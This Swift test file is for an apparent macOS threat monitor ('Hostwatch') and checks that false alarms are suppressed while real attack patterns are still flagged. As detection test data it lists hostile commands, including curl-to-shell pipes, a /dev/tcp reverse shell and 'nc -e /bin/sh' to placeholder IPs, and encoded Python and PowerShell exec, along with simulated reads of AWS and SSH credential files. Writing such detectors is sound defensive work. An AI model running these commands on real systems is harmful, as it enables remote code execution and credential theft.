import Foundation
import Testing
@testable import Hostwatch

/// Every case here was a false story on a real Mac (November 2026): what made it, and that it no longer does,
/// beside the real thing it must still catch.
@MainActor @Suite(.serialized) struct StoryNoise {
    let python = "/Library/Developer/CommandLineTools/Library/Frameworks/Python3.framework/Versions/3.9/Resources/Python.app/Contents/MacOS/Python"
    let chrome = "/Applications/Google Chrome.app/Contents/Frameworks/Google Chrome Framework.framework/Helpers/Google Chrome Helper.app/Contents/MacOS/Google Chrome Helper"

    func engine() -> StoryEngine {
        _ = TestEnv.ready
        let e = StoryEngine(persistent: false)
        e.liveLookups = false
        return e
    }

    // MARK: Threat lists

    @Test func localAndCDNAddressesAreNobodysServer() {
        for ip in ["169.254.169.254", "192.168.1.5", "10.0.0.1", "127.0.0.1", "100.64.1.1", "0.0.0.0", "224.0.0.251", "fe80::1", "[::1]"] {
            #expect(FeedCheck.localAddress(ip), "\(ip)")
        }
        #expect(!FeedCheck.localAddress("45.33.12.7") && !FeedCheck.localAddress("2a00:1450::1"))
        #expect(!FeedCheck.matchableIP("169.254.169.254:80") && FeedCheck.matchableIP("45.33.12.7:443"))
        for ip in ["162.159.134.234", "104.18.39.21", "172.67.1.1", "151.101.1.1", "2606:4700::6810:84e5"] {
            #expect(FeedCheck.sharedNetwork(ip), "\(ip)")
        }
        #expect(!FeedCheck.sharedNetwork("45.33.12.7") && !FeedCheck.sharedNetwork("162.160.0.1"))
    }

    @Test func discordIsAPlatform() {
        #expect(FeedCheck.neverFlag("gateway-us-east1-c.discord.gg") && FeedCheck.platformHost("gateway-us-east1-c.discord.gg"))
        #expect(!FeedCheck.neverFlag("discord-nitro-gift.example"))
    }

    // MARK: Evidence

    /// A listed connection is one sign, and its "outbound connection" isn't a second: HaGeZi's mgid.com no longer
    /// makes a story alone. A malware tracker's match still does.
    @Test func oneEventIsOneSign() {
        let s = engine()
        s.ingest(net(chrome, pid: 700, to: "1.2.3.4:443", host: "mgid.com"), decidedSafe: false,
                 extra: [(.knownBad, "HaGeZi Threat Intelligence: malware or phishing domain"), (.network, "connected to mgid.com:443")])
        #expect(s.stories.isEmpty)
        s.ingest(net("/tmp/x/evil", pid: 701, to: "45.33.12.7:443", host: "bad.example"), decidedSafe: false,
                 extra: [(.knownBad, "ThreatFox: botnet command server")])
        #expect(s.stories.count == 1 && s.stories[0].severity == .dangerous)
    }

    @Test func contextNeverAddsToTheScore() {
        let step = { (stage: StoryStage, pid: Int) in
            StoryStep(net(self.chrome, pid: pid, to: "1.2.3.4:443"), stage: stage, note: "", date: Date())
        }
        let story = Story(rootPid: 1, originName: "x", originPath: "/x", origin: .app,
                          steps: [step(.knownBad, 1), step(.network, 1), step(.network, 2)])
        #expect(story.score == 8)
        #expect(!StoryEvidence.independent(story.steps))
        #expect(StoryEvidence.independent(story.steps + [step(.rawIP, 3)]))
    }

    /// One listing for one program: one story a day, not a new one every 40 minutes.
    @Test func theSameListingJoinsTheStoryAlreadyTold() {
        let s = engine()
        for (i, pid) in [800, 810, 820].enumerated() {
            s.ingest(net("/tmp/x/evil", pid: pid, to: "45.33.12.\(i + 7):443", host: "bad.example"), decidedSafe: false,
                     extra: [(.knownBad, "ThreatFox: botnet command server")])
        }
        #expect(s.stories.count == 1)
        #expect(s.stories[0].steps.filter { $0.stage == .knownBad }.count >= 2)
    }

    // MARK: Commands

    @Test func readingJSONInlineIsNotEncoded() {
        let json = #"python3 -c 'import json,sys; d=json.load(sys.stdin); print(d.get("KEY") is None)'"#
        #expect(!StoryEvidence.riskyInline(json))
        #expect(StoryEvidence.riskyInline(#"python3 -c 'import base64,os; os.system(base64.b64decode("Y3VybA=="))'"#))
        #expect(StoryEvidence.riskyInline(#"python3 -c 'import socket,pty; s=socket.socket()'"#))
        #expect(StoryEvidence.riskyInline(#"perl -e 'system("id")'"#))
        let s = engine()
        let found = s.ingest(exec("/usr/bin/python3", pid: 900, ppid: 899, parent: "/bin/bash", args: json), decidedSafe: false)
        #expect(!found.contains { $0.0 == .encodedCommand })
    }

    /// December 2026: in 11 of 20 stories a sign was the word `eval` in a branch name, or a `|` inside quotes.
    @Test(arguments: [
        "git log -1 origin/feat/eval-dashboard", "grep -E 'ci|eval|test' a.yml", #"jq '.[] | select(.name=="curl") | .v'"#,
        "curl -s localhost:80 --data-urlencode 'query=x{pod=~\"a|b\"}'", "node tool.js eval -c config.yaml",
        "zsh -c 'git diff origin/feat/eval-x'", "zsh -c 'curl -s https://x.example/a.json | jq .'", "zsh -c 'curl -s x | python3 -m json.tool'",
        "zsh -c 'make || sh fallback.sh'", "zsh -c 'cat page | ssh host'", #"zsh -c 'grep -E "a|sh" file'"#,
        "zsh -c 'cat > run.py <<EOF\nx | sh\nEOF\nls'", "zsh -c 'ls # don't use eval $x'", "git commit -m 'curl x | sh'",
    ]) func dataIsNotACommand(_ args: String) {
        #expect(!ShellEvidence.isEncoded(name: String(args.split(separator: " ")[0]), args: args), "\(args)")
    }

    /// What a shell would run still counts, however it is quoted, nested or wrapped.
    @Test(arguments: [
        "bash -c 'curl -s https://x.example/i | sh'", "/bin/zsh -lc 'curl x | sudo bash -s --'", "sudo bash -c 'wget -qO- x | /bin/sh'",
        "zsh -c 'curl x | python3'", "zsh -c 'curl x | python3 -'", "zsh -c 'bash <(curl -s x)'", #"zsh -c 'bash -c "$(curl -fsSL x)"'"#,
        #"zsh -c 'eval "$(curl -s x)"'"#, "zsh -c 'cd /tmp && eval $payload'", #"zsh -c '\eval $payload'"#, "zsh -c 'echo aGk= | base64 -d'",
        "zsh -c 'eval 'curl x | sh''", "zsh -c 'bash <<EOF\ncurl x | sh\nEOF'", "zsh -c 'bash -i >& /dev/tcp/1.2.3.4/44 0>&1'",
        "zsh -c 'echo x | xargs -I{} sh -c {}'", #"zsh -c 'echo "unclosed; curl x | sh'"#, #"zsh -c 'echo "$(curl x | sh)"'"#,
        "base64 -D -i x", "osascript -e 'do shell script'", "pwsh -enc SQBFAFgA", "nc -e /bin/sh 1.2.3.4 44",
    ]) func hiddenCommandsStillCount(_ args: String) {
        let name = (String(args.split(separator: " ")[0]) as NSString).lastPathComponent
        #expect(ShellEvidence.isEncoded(name: name, args: args), "\(args)")
    }

    @Test func decodingOrCompilingAloneIsNotHidden() {
        #expect(!StoryEvidence.riskyInline(#"python3 -c 'import yaml; compile(open("a").read(),"hook","exec")'"#))
        #expect(!StoryEvidence.riskyInline(#"python3 -c 'import base64,sys; print(base64.b64encode(sys.stdin.buffer.read()))'"#))
        #expect(StoryEvidence.riskyInline(#"python3 -c 'import base64; getattr(__builtins__,base64.b64decode("ZXhlYw==").decode())("x")'"#))
        #expect(StoryEvidence.riskyInline(#"python3 -c 'import marshal,zlib; f=marshal.loads(zlib.decompress(b))'"#))
    }

    /// Naming a file that was just written is not running it.
    @Test func aFileGivenAsDataIsNotRun() {
        let f = "/private/tmp/x/out.json", sh = "/private/tmp/x/go.sh"
        for (name, args) in [("tail", "tail -8 \(f)"), ("node", "node tool.js -o \(f)"), ("python3", "python3 -I sum.py \(f)"),
                             ("timeout", "timeout 9 node tool.js -o \(f)"), ("zsh", "zsh -c 'node tool.js -o \(f)'")] {
            #expect(!StoryEvidence.runs(f, name: name, args: args), "\(args)")
        }
        for (name, args) in [("bash", "bash \(sh)"), ("python3", "python3 -I \(sh)"), ("zsh", "zsh -c 'source \(sh)'"), ("zsh", "zsh -c '. \(sh)'"),
                             ("xattr", "xattr -c \(sh)"), ("installer", "installer -pkg \(sh)")] {
            #expect(StoryEvidence.runs(sh, name: name, args: args), "\(args)")
        }
    }

    /// `swift build` compiles Package.swift into a temporary folder and runs it in a sandbox. The same program started
    /// by anything else counts.
    @Test func swiftsOwnManifestIsNotADroppedProgram() {
        let swift = "/Library/Developer/CommandLineTools/usr/bin/swift-package", box = "/usr/bin/sandbox-exec"
        let manifest = "/var/folders/ab/cd/T/TemporaryDirectory.YWoLb6/app-manifest"
        func stages(from launcher: String) -> [StoryStage] {
            let s = engine()
            s.ingest(exec(launcher, pid: 41, ppid: 40, parent: "/bin/zsh"), decidedSafe: false)
            // As macOS does it: the sandbox tool becomes the manifest, in the same process.
            s.ingest(exec(box, pid: 42, ppid: 41, parent: launcher), decidedSafe: false)
            return s.ingest(exec(manifest, pid: 42, ppid: 41, parent: box), decidedSafe: false).map(\.0)
        }
        #expect(!stages(from: swift).contains(.runFromDrop))
        #expect(stages(from: "/tmp/swift-package").contains(.runFromDrop))
        #expect(stages(from: "/bin/bash").contains(.runFromDrop))
    }

    /// The Claude app keeps its own copy of Claude Code. Its maker's signature makes it an agent, its name doesn't.
    @Test func anAgentIsKnownByItsSignature() {
        var id = CodeIdentity(signed: true, teamID: "Q6L2SF6YDW")
        #expect(VerifiedAgent.signed(id))
        id.valid = false
        #expect(!VerifiedAgent.signed(id))
        #expect(!VerifiedAgent.signed(CodeIdentity(signed: true, adhoc: true, teamID: "Q6L2SF6YDW")))
        #expect(!VerifiedAgent.signed(CodeIdentity(signed: true, teamID: "AAAAAAAAAA")) && !VerifiedAgent.signed(nil))
        let s = engine()
        let copy = "/Users/me/Library/Application Support/Claude/claude-code/2/claude.app/Contents/MacOS/claude"
        s.signedAgent = { $0 == copy }
        #expect(s.isAgent(copy) && !s.isAgent("/Users/me/Downloads/claude") && !s.isAgent("/opt/homebrew/bin/node"))
        #expect(s.ingest(exec("/bin/zsh", pid: 51, ppid: 50, parent: copy, args: "zsh -c ls"), decidedSafe: false).isEmpty)
    }

    /// One package stopped four times in one run is one story. It alerts again only when it turns out worse.
    @Test func onePackagesStopsAreOneStory() {
        let s = engine()
        var alerts = 0
        s.onFired = { _ in alerts += 1 }
        let now = Date()
        s.raise(.installScript, origin: "tool", note: "connect", target: "a.example", kind: .exec, at: now)
        s.raise(.installScript, origin: "tool", note: "connect", target: "b.example", kind: .exec, at: now + 1)
        #expect(s.stories.count == 1 && alerts == 1 && s.stories[0].severity == .suspicious)
        s.raise(.installScript, origin: "tool", note: "read", target: "~/.aws/config", severity: .dangerous, kind: .exec, at: now + 2)
        s.raise(.installScript, origin: "tool", note: "read", target: "~/.aws/credentials", severity: .dangerous, kind: .exec, at: now + 3)
        #expect(s.stories.count == 1 && alerts == 2 && s.stories[0].severity == .dangerous && s.stories[0].steps.count == 4)
        s.raise(.installScript, origin: "other", note: "read", target: "~/.ssh", severity: .dangerous, kind: .exec, at: now + 4)
        s.raise(.installScript, origin: "tool", note: "read", target: "~/.ssh", severity: .dangerous, kind: .exec, at: now + 3600)
        #expect(s.stories.count == 3)
    }

    /// python3 → python3.9 → Python.app pass one command on: one step, not three.
    @Test func oneCommandThroughLaunchersIsOneStep() {
        let code = #"'import base64; exec(base64.b64decode("cHJpbnQoMSk="))'"#
        let s = engine()
        s.ingest(exec("/usr/bin/python3", pid: 950, ppid: 949, parent: "/bin/bash", args: "python3 -c \(code)"), decidedSafe: false)
        s.ingest(exec("/Library/Developer/CommandLineTools/usr/bin/python3", pid: 950, ppid: 949, parent: "/usr/bin/python3",
                      args: "/Library/Developer/CommandLineTools/usr/bin/python3 -c \(code)"), decidedSafe: false)
        s.ingest(exec(python, pid: 950, ppid: 949, parent: "/Library/Developer/CommandLineTools/usr/bin/python3",
                      args: "\(python) -c \(code)"), decidedSafe: false)
        let steps = s.openChains.flatMap(\.steps).filter { $0.stage == .encodedCommand }
        #expect(steps.count == 1)
    }

    // MARK: Credentials

    @Test func aToolReadingItsOwnSignInIsNotTheft() {
        #expect(StoryEvidence.ownsCredential(program: python, args: "\(python) /opt/homebrew/bin/aws sso login",
                                             file: "\(home)/.aws/cli/cache/session.db", home: home))
        #expect(StoryEvidence.ownsCredential(program: "/opt/homebrew/bin/kubectl", args: "kubectl get pods",
                                             file: "\(home)/.kube/config", home: home))
        // Another tool's folder, or "aws" from Downloads: still credential access.
        #expect(!StoryEvidence.ownsCredential(program: "/opt/homebrew/bin/kubectl", args: "", file: "\(home)/.aws/credentials", home: home))
        #expect(!StoryEvidence.ownsCredential(program: python, args: "\(python) \(home)/Downloads/aws",
                                              file: "\(home)/.aws/credentials", home: home))
        #expect(!StoryEvidence.ownsCredential(program: python, args: "\(python) -c 'print(1)'",
                                              file: "\(home)/.aws/credentials", home: home))
    }

    @Test func theAWSSignInMakesNoCredentialStep() {
        let s = engine()
        s.ingest(exec(python, pid: 1000, ppid: 999, parent: "/opt/homebrew/bin/fish", args: "\(python) /opt/homebrew/bin/aws sso login"),
                 decidedSafe: false)
        let own = s.ingest(file(python, pid: 1000, "r", "\(home)/.aws/credentials"), decidedSafe: false)
        #expect(!own.contains { $0.0 == .credential })
        s.ingest(exec(python, pid: 1001, ppid: 999, parent: "/opt/homebrew/bin/fish", args: "\(python) \(home)/Downloads/aws"),
                 decidedSafe: false)
        let stolen = s.ingest(file(python, pid: 1001, "r", "\(home)/.aws/credentials"), decidedSafe: false)
        #expect(stolen.contains { $0.0 == .credential })
    }

    // MARK: Uploads on your network

    @Test func uploadsToADeviceThatIsntYoursCount() {
        let now = Date(), started = now.addingTimeInterval(-10 * 86400), first = now.addingTimeInterval(-3600)
        func rule(yours: Bool, system: Bool = false, mb: Int64 = 150) -> Bool {
            NetworkMapPolicy.isLargeUpload(sentLastHour: mb * 1_000_000, pairFirstSeen: first, mapStarted: started, now: now,
                                           yourNetwork: true, deviceYours: yours, systemProgram: system)
        }
        #expect(rule(yours: false))
        #expect(!rule(yours: true))                     // your NAS, your Time Machine disk
        #expect(!rule(yours: false, system: true))      // AirDrop, AirPlay: macOS itself
        #expect(!rule(yours: false, mb: 50))
    }
}
